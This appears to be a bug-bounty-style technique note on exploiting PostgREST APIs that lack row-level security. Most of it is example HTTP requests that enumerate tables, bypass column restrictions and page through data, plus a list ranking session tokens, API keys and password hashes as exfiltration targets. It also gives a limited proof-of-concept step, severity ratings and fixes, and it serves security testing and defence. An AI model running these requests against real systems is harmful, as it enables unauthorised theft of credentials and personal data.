# PostgREST Database Exfiltration via Direct Table Query Abuse

## Overview

PostgREST = standalone web server exposing PostgreSQL as RESTful API. Without RLS/granular role permissions, attackers query arbitrary tables/columns via URI path + `select` param → full DB exfiltration: credentials, session tokens, PII.

## Indicators of Vulnerability

- `X-Client-Info: postgrest-js/0.35.0` (or similar) header
- URI pattern `/pg/<table_name>?select=*`
- Response bodies = raw PostgreSQL JSON arrays
- Errors leak table existence: `{"code":"42501","message":"permission denied for table <name>"}`
- Requests reference DB views directly (e.g., `vw_` prefix)

## Exploitation

### 1. Identify API Pattern

```
GET /pg/vw_contract_with_orgs?select=*
GET /pg/vw_funding_with_orgs?select=*
```
Path segment after `/pg/` maps to table/view name.

### 2. Enumerate Accessible Tables

```
GET /pg/users?select=*
GET /pg/accounts?select=*
GET /pg/sessions?select=*
GET /pg/api_keys?select=*
GET /pg/credentials?select=*
```
`permission denied` → table exists but restricted; test column-level next.

### 3. Column-Level Bypass

```
GET /pg/users?select=id
GET /pg/users?select=id,email
GET /pg/users?select=id,email,created_at,updated_at
```

### 4. Filter and Pagination

```
GET /pg/users?id=eq.1
GET /pg/users?email=like.*@target.example.com
GET /pg/users?select=*&order=id.asc&limit=100&offset=0
```

### 5. Relationship Traversal

```
GET /pg/orders?select=id,user:users(id,email)
```

## PostgREST Operator Reference

| Operator | SQL Equivalent | Example |
|----------|---------------|---------|
| `eq.val` | `= val` | `?status=eq.active` |
| `neq.val` | `!= val` | `?role=neq.admin` |
| `lt.val` / `gt.val` | `< / >` | `?id=gt.100` |
| `like.*pattern*` | `LIKE %pattern%` | `?email=like.*@example.com` |
| `ilike.*pattern*` | case-insensitive `LIKE` | `?name=ilike.*admin*` |
| `is.null` | `IS NULL` | `?deleted_at=is.null` |
| `in.(a,b,c)` | `IN (a,b,c)` | `?role=in.(admin,superadmin)` |

## Validation

**CONFIRM** — verify via headers, URI patterns, PostgreSQL error codes.

**EXPLOIT** — prioritize:
- `users`/`accounts` — IDs, emails, password hashes
- `sessions`/`tokens` — active session tokens (ATO)
- `api_keys`/`secrets` — credentials for lateral movement
- `payments`/`transactions` — financial data, PII

**POC** — extract small sample (own account/limited rows) proving unauthorized access.

## Key Takeaways

- PostgREST enforces via PostgreSQL roles + RLS. Overly broad grants or missing RLS → any user queries restricted data
- Column-level access may succeed when `SELECT *` denied — always test individual columns
- P1 if session tokens/credentials/hashes accessible; P3 if non-sensitive metadata only
- Fix: enable RLS on all tables, restrict role grants to minimum columns, use views to limit exposure
